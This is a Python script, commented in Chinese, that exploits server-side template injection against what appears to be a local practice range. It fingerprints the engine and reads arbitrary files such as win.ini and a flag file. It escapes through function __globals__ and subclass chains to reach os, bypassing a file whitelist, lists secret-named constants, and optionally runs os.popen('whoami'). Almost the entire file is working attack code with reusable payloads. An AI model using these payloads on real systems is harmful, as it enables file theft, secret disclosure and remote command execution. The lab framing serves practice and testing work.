#!/usr/bin/env python3
"""SSTI 取证矩阵：一条命令跑完「求值 → open 可用性 → 路径边界 → 对象链逃逸」。

用法:
  python ssti_probe.py
  python ssti_probe.py --base http://127.0.0.1:8890 --path /api/render/template --param template
  python ssti_probe.py --rce            # 追加 os.environ / popen 证据（默认关）
  python ssti_probe.py --file ../../../../Windows/win.ini --file secret/flag.txt

注意:
- 不调用任何档位切换端点；只 GET /health 读档位。
- 用 ProxyHandler({}) 绕过本机代理（否则回环请求可能被代理吃掉）。
- 输出里 oracle 一段是「陷阱自检」：它会证明 flag 门是字面量匹配，
  不要把它当文件读证据上报。
"""
import argparse
import hashlib
import json
import sys
import urllib.error
import urllib.request

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def http(base, path, method="GET", body=None, headers=None, timeout=20):
    hd = {"Content-Type": "application/json"}
    hd.update(headers or {})
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(base + path, method=method, data=data, headers=hd)
    try:
        with OPENER.open(r, timeout=timeout) as x:
            return x.status, x.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, repr(e)


def jload(raw):
    try:
        return json.loads(raw)
    except Exception:  # noqa: BLE001
        return raw


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:8890")
    ap.add_argument("--path", default="/api/render/template")
    ap.add_argument("--param", default="template")
    ap.add_argument("--file", action="append", default=[],
                    help="要尝试读取的相对/绝对路径，可重复")
    ap.add_argument("--header", action="append", default=[], help="k=v，可重复")
    ap.add_argument("--rce", action="store_true", help="追加 os.environ / popen 证据")
    ap.add_argument("--out", default="ssti_evidence.json")
    a = ap.parse_args()

    hdrs = {}
    for h in a.header:
        k, _, v = h.partition("=")
        hdrs[k.strip()] = v.strip()

    files = a.file or ["secret/flag.txt", "C:/Windows/win.ini",
                       "../../../../Windows/win.ini"]

    def render(t):
        s, raw = http(a.base, a.path, "POST", {a.param: t}, hdrs)
        return s, jload(raw)

    results = {}

    print("== 0. 指纹 / 档位 ==")
    print("GET /health ->", http(a.base, "/health")[1].replace("\n", " "))
    s, raw = http(a.base, "/")
    print("GET / ->", raw[:300].replace("\n", " "))
    s, oa = http(a.base, "/api/openapi.json")
    print("GET /api/openapi.json ->", s, "(404 在 L>=2 是正常的)")

    print("\n== 1. 语法差分（求值成立与否）==")
    matrix = [
        ("arith", "{{7*7}}", "49"),
        ("str-mul", "{{'7'*7}}", "7777777"),
        ("dollar", "${7*7}", "${7*7}"),
        ("hash", "#{7*7}", "#{7*7}"),
        ("erb", "<%= 7*7 %>", "<%= 7*7 %>"),
    ]
    for name, t, expect in matrix:
        s, j = render(t)
        got = j.get("rendered") if isinstance(j, dict) else j
        got = str(got).strip()
        if got == t:
            verdict = "literal(未求值)"     # 负向对照：原样回显
        elif got == expect:
            verdict = "HIT"                # 正向：表达式被求值
        else:
            verdict = "?"
        print("[%-8s] %-14r -> %s | %s"
              % (name, t, verdict, json.dumps(j, ensure_ascii=False)[:160]))
        results[name] = {"payload": t, "status": s, "resp": j}

    if results["arith"].get("resp") != {"rendered": "49"}:
        # 200 + rendered:"" 的常见原因是 body 没被解析（_json_body 吞异常返回 {}），
        # 不是引擎不求值。用「错误参数名」做负向对照确认这一点。
        s2, raw2 = http(a.base, a.path, "POST", {"__no_such_param__": "{{7*7}}"}, hdrs)
        j2 = jload(raw2)
        print("!! 正向对照未命中。负向对照（故意用不存在的参数名）->", s2,
              json.dumps(j2, ensure_ascii=False)[:120])
        print("!! 两者若返回同样的空 rendered，说明请求体没被解析（或档位<5/路径不对），"
              "不是「模板未被求值」。先修 body 再下结论。")
    print("\n== 1b. 引擎判型（先定引擎再选 payload 族；{{7*7}}/{{'7'*7}} 区分不了 Jinja2 与 eval）==")
    # 2026-10-29 #797 实测：两个 worker 凭 7*'7'=7777777 判成 Jinja2，实际是 eval()，
    # 于是后续 cycler/config 类 payload 全落空。用下面四条一次定性。
    fp = [
        ("stmt-tag", "{% for i in range(2) %}{{i}}{% endfor %}"),
        ("config", "{{config}}"),
        ("cycler", "{{cycler}}"),
        ("open-obj", "{{open}}"),
    ]
    fp_hits = {}
    for name, t in fp:
        s, j = render(t)
        r = str(j.get("rendered") if isinstance(j, dict) else j)
        fp_hits[name] = r
        print("[%-9s] %s" % (name, json.dumps(j, ensure_ascii=False)[:200]))
        results["fp:" + name] = {"status": s, "resp": j}
    if "{%" in fp_hits["stmt-tag"] and "{{error:" in fp_hits["stmt-tag"]:
        engine = "自研 eval + 受限 env（{% %} 不求值、异常原文回吐）"
    elif "01" in fp_hits["stmt-tag"]:
        engine = "Jinja2 家族（语句标签生效）"
    else:
        engine = "未知（看上面四条原始回显自判）"
    if "function" in fp_hits["open-obj"]:
        engine += "；env 注入了宿主函数 open（→ 走 3b 一步法）"
    print(">> 判定引擎:", engine, "| 报告首句请照此写，别写「Jinja2」除非 stmt-tag 真的循环了")

    print("\n== 2. 认证门自检（openapi 声明 auth:true 是否真校验）==")
    s_anon, _ = render("{{7*7}}")
    print("无 Authorization 直连 ->", s_anon, "(200 即「声明需鉴权、实现未校验」)")

    print("\n== 3. open 可用性 + 路径边界（A/B/C 档）==")
    for f in files:
        payload = "{{open(%r).read()}}" % f
        s, j = render(payload)
        print("[read %s] %s" % (f, json.dumps(j, ensure_ascii=False)[:300]))
        results["read:" + f] = {"status": s, "resp": j}
    probe_write = "{{open('ssti_poc.txt','w').write('')}}"
    s, j = render(probe_write)
    print("[write-in-root]", json.dumps(j, ensure_ascii=False)[:160], "(返回数字=可写)")

    print("\n== 3b. 一步法：注入函数的 __globals__ = 宿主模块命名空间（首选）==")
    # 2026-10-29 #784 实测：env 里的 open=_safe_open 是宿主模块的真实函数，
    # __globals__ 直接给出 os/sys/subprocess 与全部模块级常量（USERS / *_FLAG），
    # 且经此拿到的内建 open / os.popen 完全绕过 _safe_open 的 FILES_ROOT 白名单。
    one_shot = [
        ("fnobj", "{{open}}"),
        ("kind", "{{open.__class__.__name__}}"),
        ("globals-type", "{{open.__globals__.__class__.__name__}}"),
        ("globals-keys", "{{[k for k in open.__globals__ if not k.startswith('_')]}}"),
        ("os", "{{open.__globals__['os']}}"),
        ("getcwd", "{{open.__globals__['os'].getcwd()}}"),
        ("bypass-open", "{{open.__globals__['__builtins__'].open('C:/Windows/win.ini').read()[:60]}}"),
        # 2026-10-29 #802：__builtins__ 的类型不是常量 —— 必须先判型再选取值形式
        ("builtins-kind", "{{open.__globals__['__builtins__'].__class__.__name__}}"),
        # 陷阱自检：模块 globals 不含 builtins 名字 → 回 {{error:'open'}}（HTTP 仍 200）
        ("trap-['open']", "{{open.__globals__['open']}}"),
        # 陷阱自检：本靶场这条链的 __builtins__ 是 module，不能下标 → {{error:'module' object is not subscriptable}}
        ("trap-builtins[]", "{{open.__globals__['__builtins__']['open']}}"),
        ("secrets", "{{[k for k in open.__globals__ if 'FLAG' in k or 'KEY' in k or 'SECRET' in k]}}"),
    ]
    one_shot_ok = False
    for name, t in one_shot:
        s, j = render(t)
        r = j.get("rendered") if isinstance(j, dict) else j
        print("[%-12s] %s" % (name, json.dumps(j, ensure_ascii=False)[:240]))
        results["oneshot:" + name] = {"status": s, "resp": j}
        if name == "globals-keys" and isinstance(r, str) and "os" in r:
            one_shot_ok = True
    if a.rce and one_shot_ok:
        # __builtins__ 可能是 module（宿主本体 globals）也可能是 dict（warnings 等模块的 globals），
        # 两种取法互斥，写错只回 200 + {{error:...}}。按上面 builtins-kind 的结果选。
        bkind = results.get("oneshot:builtins-kind", {}).get("resp")
        bkind = bkind.get("rendered") if isinstance(bkind, dict) else bkind
        btail = ".open('C:/Windows/win.ini').read()[:60]" if bkind == "module" \
            else "['open']('C:/Windows/win.ini').read()[:60]"
        print(">> builtins 类型:", bkind or "?", "→ 取值形式:", btail.split("(")[0])
        s, j = render("{{open.__globals__['__builtins__']%s}}" % btail)
        print("[bypass-open-typeaware] %s" % json.dumps(j, ensure_ascii=False)[:240])
        results["oneshot:bypass-open-typeaware"] = {"status": s, "resp": j}
        for name, tail in [("popen", "popen('whoami').read()"),
                           ("environ", "environ.get('USERNAME')")]:
            s, j = render("{{open.__globals__['os'].%s}}" % tail)
            print("[oneshot %-8s] %s" % (name, json.dumps(j, ensure_ascii=False)[:240]))
            results["oneshot:" + name] = {"status": s, "resp": j}
    if not one_shot_ok:
        print("(一步法不可用：注入的 open 可能不是宿主 Python 函数 → 回落第 4 段子类链)")

    print("\n== 4. 子类链（一步法的回落路径；按能力选类，不硬编码下标、不依赖 _wrap_close）==")
    sel = "''.__class__.__mro__[1].__subclasses__()"
    # 子类表随进程/已导入模块变化（同一份代码实测 145 / 336 / 349），
    # _wrap_close 可能不存在；按「__init__ 是 Python 函数且 globals 里有 sys」选类才稳。
    COND = ("c.__init__.__class__.__name__=='function' "
            "and 'sys' in c.__init__.__globals__")
    for name, t in [
        ("count", "{{%s.__len__()}}" % sel),
        ("names", "{{[c.__name__ for c in %s][:5]}}" % sel),
        ("pick", "{{[c.__name__ for c in %s if %s][:12]}}" % (sel, COND)),
    ]:
        s, j = render(t)
        print("[%-6s] %s" % (name, json.dumps(j, ensure_ascii=False)[:240]))
        results["obj:" + name] = {"status": s, "resp": j}

    esc = ("{{[c for c in %s if %s][0]"
           ".__init__.__globals__['sys'].modules['os'].%s}}")
    for name, tail in [("getcwd", "getcwd()"),
                       ("username", "environ.get('USERNAME')")]:
        s, j = render(esc % (sel, COND, tail))
        print("[escape %-8s] %s" % (name, json.dumps(j, ensure_ascii=False)[:240]))
        results["escape:" + name] = {"status": s, "resp": j}
    if a.rce:
        s, j = render(esc % (sel, COND, "popen('whoami').read()"))
        print("[escape popen   ] %s" % json.dumps(j, ensure_ascii=False)[:240])
        results["escape:popen"] = {"status": s, "resp": j}

    # 第二选择器 catch_warnings（#802 实测）：按名字过滤，不用别人 payload 里的 [229] 下标。
    # 该链的 __builtins__ 是 dict → 必须 ['__import__']，写 .__import__ 会回 {{error:'dict' object ...}}。
    cw = "{{[c for c in %s if c.__name__=='catch_warnings'][0]" \
         ".__init__.__globals__['__builtins__']['__import__']('os').popen('whoami').read()}}"
    s, j = render(cw % sel)
    print("[catch_warnings] %s" % json.dumps(j, ensure_ascii=False)[:240])
    results["escape:catch_warnings"] = {"status": s, "resp": j}

    print("\n== 5. flag 门自检（陷阱，不要当证据）==")
    s, j = render("{{'FLAG' + '{oracle_probe_only}'}}")
    has_flag = isinstance(j, dict) and "flag" in j
    print("字面量拼接是否也发 flag ->", has_flag, json.dumps(j, ensure_ascii=False)[:200])
    if has_flag:
        print("!! flag 门 = 输出里出现 'FLAG{'，与文件系统无关；"
              "报告必须用第 3 段的真实读文件结果，不能用这条。")
    results["oracle"] = {"status": s, "resp": j, "literal_flag_issued": has_flag}

    print("\n== 6. flag 台账验真（/__ledger：只存指纹，公开不泄露明文）==")
    s, raw = http(a.base, "/__ledger")
    ledger = jload(raw)
    digests = {}
    if isinstance(ledger, dict):
        for it in ledger.get("flags") or []:
            if isinstance(it, dict) and it.get("digest"):
                digests[it["digest"]] = it
    elif isinstance(ledger, list):
        for it in ledger:
            if isinstance(it, dict) and it.get("digest"):
                digests[it["digest"]] = it
    seen_flags = set()
    for name, r in results.items():
        resp = r.get("resp")
        if isinstance(resp, dict) and resp.get("flag"):
            seen_flags.add(resp["flag"])
    if not digests:
        print("(未拿到台账；该端点可能不属于本实现，跳过)")
    for flag in seen_flags:
        d = hashlib.sha256(flag.encode()).hexdigest()[:32]
        hit = digests.get(d)
        print("[flag] %s -> digest %s %s"
              % (flag, d, ("在台账中 at=" + str(hit.get("at"))) if hit else "!! 不在台账（可疑/伪造）"))
        if not hit:
            print("!! 该 flag 未被靶场签发过，禁止写入证据。")
    results["ledger"] = {"status": s, "digests": list(digests)[:20]}

    with open(a.out, "w", encoding="utf-8") as fh:
        json.dump(results, fh, ensure_ascii=False, indent=2)
    print("\n证据已存:", a.out)

    if results["arith"]["status"] != 200:
        print("!! 端点不可用：检查档位（level<5 时 404）与路径/参数名。")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
